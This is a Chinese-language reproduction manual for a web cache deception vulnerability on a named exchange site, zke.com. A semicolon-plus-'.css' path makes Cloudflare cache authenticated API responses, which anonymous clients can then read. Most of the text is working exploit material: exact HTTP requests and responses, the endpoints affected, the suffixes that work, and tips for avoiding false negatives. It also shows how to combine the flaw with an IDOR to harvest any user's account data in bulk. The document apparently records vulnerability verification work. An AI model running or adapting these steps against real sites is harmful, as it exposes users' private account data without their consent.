# zke.com /fe-co-api 分号 + 静态后缀缓存欺骗（Web Cache Deception）复现手册

## 一、结论
`/fe-co-api/<handler>;.css?...` 这样的路径：
- **源站（Spring）**：把 `;` 之后的内容当路径/matrix 参数剥离，仍然路由到原业务 handler，正常鉴权、正常返回带 `exchange-token` 的用户数据；
- **边缘（Cloudflare）**：只按 URL 后缀判静态资源，给响应打 `cache-control: max-age=14400` 并写入公共缓存，缓存键按 `Origin` 分区、不含 Cookie / `exchange-token`。
结果：**一条带会话的 200 JSON 被 4 小时内任意匿名客户端原样取回**。

## 二、前置条件
1. 任意普通用户账号的 `exchange-token`（64 位小写 hex，注册/登录后签发；仅作请求头，不是 Cookie，也不能伪造）。
2. 请求头 `Origin: https://www.zke.com`（CF 缓存键按 Origin 分区；任意 HTTP 客户端都能自设）。
3. 先用带 token 的请求把该 URL 预热（MISS），之后同一 URL 在 max-age 内取 HIT。
4. 分号必须原样到源站：`curl --path-as-is`，或 python 直接拼 URL（requests 对已构造 URL 不转义 `;`）。

## 三、三步判定（顺序不可换，单发不可定论）

### 1) 带 token 预热
```
GET /fe-co-api/get_user_info;.css?originUid=<TARGET_UID>&companyId=1714&z=<random> HTTP/2
Host: www.zke.com
Origin: https://www.zke.com
User-Agent: <ARTEX_UA>
exchange-token: <REDACTED>

HTTP/2 200
content-type: application/json;charset=UTF-8
cache-control: max-age=14400
cf-cache-status: MISS
{"code":"0","msg":"Succeeded","data":{"uid":<TARGET_UID>,"count":3,"contractCount":3,"agentFlag":0,"companyId":1714,"bonusAmount":0,...}}
```
判据：**MISS** + `max-age=14400` + body 里 `data.uid` 等于请求的 originUid（说明业务 handler 真的执行了）。

### 2) 匿名复取
同一 URL，**去掉 exchange-token、去掉 Cookie**，只留 UA + Origin：
```
HTTP/2 200
age: 1
cache-control: max-age=14400
cf-cache-status: HIT
{"code":"0","msg":"Succeeded","data":{"uid":<TARGET_UID>,"count":3,"contractCount":3,...}}
```
判据：`cf-cache-status: HIT` + `age: 1` + body 与步骤 1 一致 → 缓存欺骗成立。

### 3) 阴性对照（必须做，否则会把"匿名可读"误判成接口无鉴权）
- 不带 `Origin`（或 `Origin: https://evil.example`）请求同一 URL → `cf-cache-status: MISS`，body `{"code":"10002","data":null,"msg":"User is not logged in","succ":false}` ⇒ 接口本身仍需登录，HIT 完全来自缓存；
- 换一个随机 `z` 值 → MISS（query 进缓存键），说明必须打同一 URL。

## 四、放大：与 originUid 无属主校验叠加
`get_user_info` 不校验 `originUid` 是否属于 token 所属账号（见库内 IDOR 条目）。因此验证者**无需受害者点链接**：用自己的 token 把任意目标 uid 的账户统计批量写进边缘缓存 → 匿名逐个读回。逐客户验伤时应把这条作为影响面说明。

## 五、通用化（同接口族 / 同后缀）
- 后缀：`.css` / `.js` / `.png` / `.woff2` / `.ico` 均成立（边缘按后缀缓存，不看 content-type）；
- 已复现接口：
  - `/fe-co-api/get_user_info;.css`
  - `/fe-co-api/get_bonus_list;.css`
  - `/fe-co-api/follow/follow_symbol_balance;.css`

## 六、常见失败原因
1. **没带 Origin** → 落到不同缓存键，永远 MISS（最常见假阴性）。
2. 每次换新的 `z` 但没先用带 token 请求预热**同一个 z** → MISS 是正常的，别急着判否。
3. 客户端把 `;` 编码成 `%3B`，或被网关归一化 → 必须 `--path-as-is`。
4. 本地有系统代理/TUN 时走了代理，响应头被改写或拿到挑战页 → `--noproxy '*'`。
5. 目标事后加了 Cache Rule（缓存键忽略 query / 按 content-type 排除 JSON / 对 /fe-co-api 前缀不缓存）→ 先看 `cf-cache-status` 再下结论。